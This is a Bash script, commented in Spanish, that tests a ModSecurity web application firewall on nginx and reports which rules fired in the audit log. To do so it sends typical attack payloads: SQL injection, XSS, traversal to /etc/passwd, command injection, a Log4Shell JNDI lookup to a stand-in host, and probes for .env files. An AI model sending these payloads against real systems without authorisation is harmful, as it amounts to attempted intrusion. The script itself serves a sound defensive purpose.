#!/usr/bin/env bash
# Prueba el WAF contra un sitio con payloads de ataque típicos.
# Uso: ./waf-test.sh <dominio> [destino]   (destino default: http://127.0.0.1)
# Modo detect: respuestas normales + reglas en el audit log.  Modo block: 403.
set -uo pipefail
D="${1:?Uso: $0 <dominio> [http://IP:puerto]}"; T="${2:-http://127.0.0.1}"
CONF=/etc/nginx/modsec/modsecurity.conf
AUDIT="${WAF_AUDIT_LOG:-$(awk '$1=="SecAuditLog"{print $2}' "$CONF" 2>/dev/null | tail -1)}"
AUDIT="${AUDIT:-/var/log/nginx/modsec_audit.log}"
before=$(stat -c %s "$AUDIT" 2>/dev/null || echo 0)

declare -a TESTS=(
  "Normal|/"
  "SQLi|/?id=1%27%20OR%20%271%27%3D%271"
  "XSS|/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
  "LFI|/?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd"
  "RCE|/?cmd=%3Bcat%20%2Fetc%2Fpasswd"
  "Log4Shell|/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.tld%2Fa%7D"
  "Ruta .env|/.env"
  "Telescope|/telescope"
)
printf '%-12s %s\n' "PRUEBA" "HTTP"
for t in "${TESTS[@]}"; do
  name="${t%%|*}"; path="${t#*|}"
  code=$(curl -s -o /dev/null -w '%{http_code}' -H "Host: $D" "$T$path")
  printf '%-12s %s\n' "$name" "$code"
done
code=$(curl -s -o /dev/null -w '%{http_code}' -H "Host: $D" -A "sqlmap/1.8" "$T/")
printf '%-12s %s\n' "UA sqlmap" "$code"

sleep 1
echo
echo "Reglas disparadas (audit log $AUDIT):"
tail -c +"$((before+1))" "$AUDIT" 2>/dev/null \
  | grep -oE '\[id "[0-9]+"\] \[rev "[^"]*"\] \[msg "[^"]*"|"ruleId":"[0-9]+"' \
  | sed -E 's/\[id "([0-9]+)"\] \[rev "[^"]*"\] \[msg "([^"]*)"/\1  \2/; s/"ruleId":"([0-9]+)"/\1/' \
  | sort | uniq -c | sort -rn | head -20
